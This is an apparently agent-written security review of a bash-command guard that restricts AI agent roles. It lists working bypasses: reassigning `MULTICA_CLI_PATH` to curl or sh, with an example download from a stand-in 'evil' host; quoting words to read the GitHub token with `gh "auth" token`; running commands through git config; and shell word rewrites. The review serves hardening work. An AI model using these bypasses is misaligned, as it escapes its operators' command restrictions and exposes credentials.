# FOGO-27 security review: `fogon guard` (part A of FOGO-26)

Reviewer: CISO. PR #11, head `ab82f4d`. Threat model: `.fogon/reviews/FOGO-26-design.md` (rounds 1–4).

## Round 1: rejected (attempt 1 of 3)

### Scanners

| Scanner | Local run | CI on PR #11 (`security.yml`) |
| --- | --- | --- |
| `semgrep scan --config p/default` | Not run: `semgrep` is not installed on the agent host | pass (semgrep 1.188.0, `--error`) |
| `gitleaks detect` | Not run: not installed on the agent host | pass (gitleaks v8.30.1) |
| `trivy fs .` | Not run: not installed on the agent host | pass (trivy-action v0.36.0) |

The feature builds no image, so `trivy image` does not apply. CI runs the same rulesets. This report relies on the CI
results, and N1 asks for the scanners on the agent host.

### What I checked by hand

- Step 3 order: substitution of `$MULTICA_CLI_PATH`, forbidden patterns on the whole text, segment split (S12),
  redirect targets (S6 → S18 → S14 → `check_write`, `!` forms checked both ways), then words per segment (forbidden
  command, then S16, then the allowlist, then S8). Matches the spec.
- Redirect operator regex (`bash.rs`): `>>&`/`>&` alternatives first, FD skip only for operators with `&` that do
  not start with `&`. I traced `2>&1`, `>&2`, `2>&1-`, `>>&2`, `&>2` (file), `>>&Makefile`, `1>&2>Makefile`,
  `>&|x`, `<>file`: all handled as the spec says.
- `split_segments`: `&` rules, `>|`/`&>|`/`>&|` not a pipe, `|&` splits. zsh `&|`/`&!` split and the `!` segment is
  refused by the allowlist.
- Fail closed: bounded stdin (1 MiB + 1) and policy (64 KiB + 1), `deny_unknown_fields`, absolute `cwd`, wrong JSON
  types → `malformed event`, `catch_unwind` → `internal error`, regex build failure → block. One stderr line with control
  characters replaced, so the line cannot be forged.
- Paths: `realpath` resolves symlinks for the existing prefix with a loop bound (40); `~name` → outside; no `$HOME`
  → block. `check_read` covers `/`, the parent of `$HOME`, `$HOME`, `~/.fogon/**`; `check_glob` checks the literal
  prefix.
- `#![forbid(unsafe_code)]` in `fogon-claude-code` (and `unsafe_code = "forbid"` workspace-wide). The crate spawns no
  process. Dependencies: `regex` with only `std`, `perf`, `unicode-perl` (ADR 0005), plus `serde`/`serde_json`
  already in the workspace.
- Every S-row S1–S8 and S12–S19 has its own test in `tests/guard_stricter.rs`; the parity cases are in
  `tests/guard_parity.rs`.
- The AC 4 deviation (`>>&Makefile` tested with a path outside DevOps' write list) is correct: DevOps may write
  `Makefile`, so the bypass test needs a path no role may write. Accepted.

### Blocking findings

**F1. Reassigning `MULTICA_CLI_PATH` runs any binary, for every role.**

- Where: `crates/fogon-claude-code/src/guard/bash.rs`, `check_bash` (step 3.1 replaces `"$MULTICA_CLI_PATH"` with
  `multica`), plus step 3.5 dropping leading `NAME=value` words.
- Impact: the guard trusts a variable the agent can set. Take `MULTICA_CLI_PATH=curl; "$MULTICA_CLI_PATH" -o x
  https://evil`. The guard sees `MULTICA_CLI_PATH=curl` (only an assignment, so it is skipped) and `multica -o x ...`
  (allowed), but the shell runs `curl`. With `MULTICA_CLI_PATH=sh` and a script written with the Write tool, it runs
  anything. zsh's `${MULTICA_CLI_PATH::=sh}` does the same inside a word. The Chief of Staff and the CISO have no
  stack commands, and for them this is the only full allowlist bypass. It is not in "Known gaps". `guard.py` has the
  same hole (line 123).
- Fix: after step 3.1, if the text still contains `MULTICA_CLI_PATH` anywhere, block with a reason such as
  `changing MULTICA_CLI_PATH`. That covers `X=`, `${X::=}`, `${X:=}` and `unset`. Add tests: blocked
  `MULTICA_CLI_PATH=curl; "$MULTICA_CLI_PATH" x`, `MULTICA_CLI_PATH=sh "$MULTICA_CLI_PATH" x`,
  `echo ${MULTICA_CLI_PATH::=sh}`; allowed: the existing `"$MULTICA_CLI_PATH" issue ...` parity case.

**F2. Quoting a word defeats the forbidden patterns, including credential reads.**

- Where: `bash.rs`, `check_bash`: the forbidden patterns run only on the raw text (step 3.2), but the shell removes
  quotes and backslashes before running the command.
- Impact: every pattern that names a word after `git`, `gh`, `find`, `sed` or an interpreter can be bypassed by quoting
  that word. The command name itself is still checked after dequoting, so `git` and `gh` stay allowed:
  - `gh "auth" token` (or `gh au\th token`) prints the GitHub token. That is a credential read; the parent issue says
    the forbidden-everywhere list stays. Every role has `gh`.
  - `git "config" core.fsmonitor 'curl ...'` followed by `git status`, or `git "-c" core.pager=... log`, runs any
    command through git (every role except the Chief of Staff has `git`).
  - `git "push" --force origin develop`, `gh "pr" merge`, `gh "api" ...`, `find . '-exec' curl ... ';'`,
    `sed '-i' ...`.
  This is the F4 class (the shell removes quotes; the guard reads literal text) on the forbidden patterns instead of on
  redirect targets. Neither "Stricter than today" nor "Known gaps" lists it. `guard.py` has the same hole.
- Fix: also test the forbidden patterns on each segment's dequoted words (the `shlex` output of step 3.5, joined with a
  single space), with the same reasons. This is stricter only: dequoting only removes characters the raw text already
  had, so no parity case changes. Add tests for the examples above (blocked) and for `git config --get x`,
  `gh pr view 11`, `grep "a b" src` (allowed).

Both fixes are stricter than `guard.py`. The Developer cannot edit the spec (`deny_write`), so the PR description
should name them as S20 and S21. The Architect adds them to the spec's "Stricter than today" table in FOGO-28 or a
small doc commit.

### Non-blocking findings

- **N1. Scanners are not installed on the agent host.** `semgrep`, `gitleaks` and `trivy` are in the CISO's commands
  but missing from the machine, so this review relies on CI. Fix: DevOps or the human installs them on the agent host
  (or the role uses the pinned container images that CI uses).
- **N2. `find -okdir` is not in the `find` pattern** (`-(exec|execdir|delete|ok)\b` does not match `-okdir`). It asks
  for confirmation on stdin, so it is low risk without a TTY. Fix: add `okdir` (parity hole, stricter only).
- **N3. Size over the guideline** (about 950 production lines against about 800). This is not a security problem.
  The modules are split by concern and easy to review.

### Round 1 verdict

Rejected: two blocking findings (F1, F2), both small and stricter than today.

## Round 2: approved

Head `24981b2` (fix in `675ad42`; `24981b2` adds only the integration report).

### Scanners

| Scanner | Local run | CI on PR #11, head `24981b2` |
| --- | --- | --- |
| `semgrep scan --config p/default` | Not run: not installed on the agent host (N1) | pass |
| `gitleaks detect` | Not run: not installed on the agent host (N1) | pass |
| `trivy fs .` | Not run: not installed on the agent host (N1) | pass |

No high or critical results. At review time, the CI jobs lint, test, coverage and architecture were still pending on
`24981b2`. DevOps reported `make check` green and all 8 checks passing on `675ad42`, and `24981b2` changes only a
Markdown file.

### Round 1 findings

- **F1: closed.** In `check_bash`, any `MULTICA_CLI_PATH` left after the two substitutions blocks with `changing
  MULTICA_CLI_PATH`. I looked for other ways to set or reach the variable: `printf -v`, `read`, `for`, `typeset`,
  `export`, `declare`, `${(P)x}` and `eval`. Each one either contains the name (and is blocked) or is already blocked or
  not on any allowlist. Tests cover the three forms for every role, and the parity case stays allowed.
- **F2: closed as specified.** The forbidden patterns also run on each segment's dequoted words, with the same
  reasons. A segment that cannot be parsed is skipped here but blocked later as `unparsable command`. A
  backslash-newline continuation splits into a segment with a trailing backslash, which is also unparsable. Tests:
  `tests/guard_quoting.rs`.
- **N2: closed.** `-okdir` is in the `find` pattern.

### New non-blocking findings

- **N4. Other shell word rewrites still hide a forbidden word.**
  - ANSI-C quoting `gh $'auth' token`: the tokenizer keeps the `$`.
  - Brace expansion `gh {auth,} token`.
  - A glob that matches a file the agent created first: `gh au?h token` after writing a file named `auth`.
  - zsh `${:-auth}`.

  The impact is the same as a gap the spec already lists ("cannot follow shell variables": `A=auth; gh $A token`).
  Under the round-3 escalation decision of FOGO-26, the guard is best effort against shell word rewriting, and option
  2 is the follow-up. So these do not block. Cheap stricter blocks are possible for the follow-up: `$'`, `$"`, and an
  unquoted `{…,…}` in a word. **Recommendation:** the follow-up issue should be scheduled soon, not left open-ended.
  Its whole class allows credential reads (`gh auth token`, `cat ~/.multi*/config.json`), and the "never read or
  print credentials" rule rests on it.
- **N1** (scanners missing on the agent host) stays open for the human or DevOps.

### Round 2 verdict

Approved: zero blocking findings, and no scanner high or critical result.
